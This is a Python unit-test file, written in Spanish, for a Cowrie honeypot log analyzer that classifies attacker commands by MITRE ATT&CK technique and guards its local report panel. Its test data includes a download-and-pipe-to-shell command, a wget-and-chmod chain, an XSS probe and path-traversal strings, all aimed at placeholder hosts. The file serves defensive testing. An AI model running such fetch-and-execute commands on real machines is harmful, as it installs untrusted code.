import sys
import tempfile
import unittest
from pathlib import Path

RAIZ = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(RAIZ / "analizador"))

from analizar import (  # noqa: E402
    generar_informe, leer_eventos, nombre_informe, render_html, resumir, segmentar, texto_descarga,
)
from panel import fragmento, peticion_permitida, ruta_informe  # noqa: E402
from tecnicas import clasificar  # noqa: E402

MUESTRA = Path(__file__).with_name("muestra_cowrie.json")


def ids(tecnicas):
    return [t[0] for t in tecnicas]


class TestClasificar(unittest.TestCase):
    def test_comando_encadenado_da_varias_tecnicas(self):
        r = ids(clasificar("cd /tmp; wget http://x.invalid/a && chmod +x a"))
        self.assertIn("T1105", r)
        self.assertIn("T1222.002", r)

    def test_comando_inocuo_no_da_tecnicas(self):
        self.assertEqual(clasificar("ls"), [])

    def test_descarga_y_ejecucion_por_tuberia(self):
        r = ids(clasificar("curl -s http://descargas.invalid/i.sh | sh"))
        self.assertIn("T1105", r)
        self.assertIn("T1059.004", r)

    def test_texto_de_archivo_escrito_sin_url(self):
        e = {"eventid": "cowrie.session.file_download", "destfile": "/root/.ssh/authorized_keys",
             "shasum": "da713156fbf0e87ec4722d2903514145608b4ceaa89f71eeddfd2f21f074e342"}
        self.assertEqual(texto_descarga(e), "archivo escrito: /root/.ssh/authorized_keys (SHA-256 da713156fbf0…)")
        self.assertEqual(texto_descarga({"url": "http://a.invalid/x", "shasum": "ab12"}),
                         "descarga: http://a.invalid/x (SHA-256 ab12…)")

    def test_sin_duplicados(self):
        r = ids(clasificar("wget http://a.invalid/x; curl -O http://b.invalid/y"))
        self.assertEqual(r.count("T1105"), 1)

    def test_palabra_dentro_de_otra_no_cuenta(self):
        # "ps" dentro de "https" o "psql" no es descubrimiento de procesos
        self.assertNotIn("T1057", ids(clasificar("psql -c 'select 1'")))


class TestLeerEventos(unittest.TestCase):
    def test_salta_lineas_corruptas_y_vacias(self):
        eventos = leer_eventos(str(MUESTRA))
        self.assertEqual(len(eventos), 11)
        self.assertTrue(all("eventid" in e for e in eventos))

    def test_ruta_inexistente_devuelve_lista_vacia(self):
        self.assertEqual(leer_eventos("no/existe/cowrie.json"), [])


class TestResumir(unittest.TestCase):
    def setUp(self):
        self.r = resumir(leer_eventos(str(MUESTRA)))

    def test_recuentos(self):
        self.assertEqual(self.r["atacantes"], 2)
        self.assertEqual(self.r["intentos"], 5)
        self.assertEqual(self.r["accesos"], 1)
        self.assertEqual(self.r["comandos"], 2)

    def test_top_passwords(self):
        self.assertEqual(self.r["top_passwords"][0], ("123456", 2))

    def test_tecnicas(self):
        tecnicas = {t[0]: t[2] for t in self.r["tecnicas"]}
        self.assertEqual(tecnicas["T1110"], 1)
        self.assertEqual(tecnicas["T1082"], 1)
        self.assertEqual(tecnicas["T1053.003"], 1)

    def test_sesiones_ordenadas_con_ip(self):
        self.assertEqual([s["ip"] for s in self.r["sesiones"]], ["10.66.0.21", "10.66.0.22"])

    def test_resumen_vacio(self):
        r = resumir([])
        self.assertEqual((r["atacantes"], r["intentos"], r["sesiones"]), (0, 0, []))


class TestRenderHtml(unittest.TestCase):
    def test_escapa_texto_del_atacante(self):
        eventos = leer_eventos(str(MUESTRA)) + [{
            "eventid": "cowrie.command.input", "src_ip": "10.66.0.22", "session": "bbb222",
            "input": "<script>alert(1)</script>", "timestamp": "2026-12-03T10:05:02.000000Z",
        }]
        html = render_html(resumir(eventos))
        self.assertIn("&lt;script&gt;", html)
        self.assertNotIn("<script>alert", html)

    def test_informe_vacio(self):
        self.assertIn("Sin actividad", render_html(resumir([])))

    def test_enlaza_a_mitre(self):
        html = render_html(resumir(leer_eventos(str(MUESTRA))))
        self.assertIn("https://attack.mitre.org/techniques/T1053/003/", html)


def sesion(sid, ip, inicio, fin):
    """Dos eventos de una sesión: conexión en `inicio` y cierre en `fin` (HH:MM:SS)."""
    return [
        {"eventid": "cowrie.session.connect", "session": sid, "src_ip": ip,
         "timestamp": f"2026-12-03T{inicio}.000000Z"},
        {"eventid": "cowrie.session.closed", "session": sid, "src_ip": ip,
         "timestamp": f"2026-12-03T{fin}.000000Z"},
    ]


class TestSimulaciones(unittest.TestCase):
    def setUp(self):
        # Dos tandas: la segunda empieza 5 minutos después de que termine la primera.
        self.eventos = (sesion("a", "10.66.0.130", "10:00:00", "10:00:20")
                        + sesion("b", "10.66.0.131", "10:00:50", "10:01:30")
                        + sesion("c", "10.66.0.130", "10:06:30", "10:06:40"))

    def test_hueco_largo_separa_simulaciones(self):
        sims = segmentar(self.eventos)
        self.assertEqual([s["n"] for s in sims], [1, 2])
        self.assertEqual(sims[0]["sesiones"], 2)
        self.assertEqual((sims[0]["inicio"], sims[0]["fin"]), ("2026-12-03T10:00:00", "2026-12-03T10:01:30"))
        self.assertEqual(sims[1]["sesiones"], 1)

    def test_cada_simulacion_lleva_solo_sus_eventos(self):
        sims = segmentar(self.eventos)
        self.assertEqual({e["session"] for e in sims[0]["eventos"]}, {"a", "b"})
        self.assertEqual({e["session"] for e in sims[1]["eventos"]}, {"c"})

    def test_hueco_corto_no_separa(self):
        self.assertEqual(len(segmentar(self.eventos, hueco=600)), 1)

    def test_sin_eventos(self):
        self.assertEqual(segmentar([]), [])

    def test_nombre_del_informe(self):
        sim = segmentar(self.eventos)[1]
        self.assertEqual(nombre_informe(sim), "simulacion-2-2026-12-03-1006.html")

    def test_generar_informe_escribe_el_archivo(self):
        with tempfile.TemporaryDirectory() as carpeta:
            ruta = generar_informe(self.eventos, 1, carpeta)
            self.assertEqual(ruta.name, "simulacion-1-2026-12-03-1000.html")
            html = ruta.read_text(encoding="utf-8")
            self.assertIn("Simulación 1", html)
            self.assertIn("10.66.0.131", html)
            self.assertNotIn("10:06:30", html)

    def test_simulacion_inexistente(self):
        with tempfile.TemporaryDirectory() as carpeta:
            for n in (0, 3, -1):
                with self.assertRaises(LookupError):
                    generar_informe(self.eventos, n, carpeta)


class TestPanel(unittest.TestCase):
    def test_solo_sirve_informes_con_nombre_valido(self):
        with tempfile.TemporaryDirectory() as carpeta:
            (Path(carpeta) / "simulacion-1-2026-12-03-1000.html").write_text("x", encoding="utf-8")
            self.assertIsNotNone(ruta_informe(carpeta, "simulacion-1-2026-12-03-1000.html"))
            for malo in ("../cowrie.json", "simulacion-1-2026-12-03-1000.html/../../x",
                         "%2e%2e/x", "simulacion-9-2026-12-03-1000.html", ""):
                self.assertIsNone(ruta_informe(carpeta, malo), malo)

    def test_fragmento_en_vivo(self):
        html = fragmento(leer_eventos(str(MUESTRA)), Path("no-existe"))
        self.assertIn("crontab -l", html)
        self.assertIn("Generar informe", html)
        self.assertIn('action="/informes/1"', html)

    def test_solo_acepta_peticiones_locales(self):
        self.assertTrue(peticion_permitida("127.0.0.1:8080", None))
        self.assertTrue(peticion_permitida("localhost:8080", "http://localhost:8080"))
        # DNS rebinding: el navegador manda el dominio del atacante en Host
        self.assertFalse(peticion_permitida("evil.example:8080", None))
        self.assertFalse(peticion_permitida(None, None))
        # CSRF: formulario enviado desde otra web
        self.assertFalse(peticion_permitida("127.0.0.1:8080", "https://evil.example"))

    def test_fragmento_sin_actividad(self):
        self.assertIn("Sin actividad", fragmento([], Path("no-existe")))


if __name__ == "__main__":
    unittest.main()
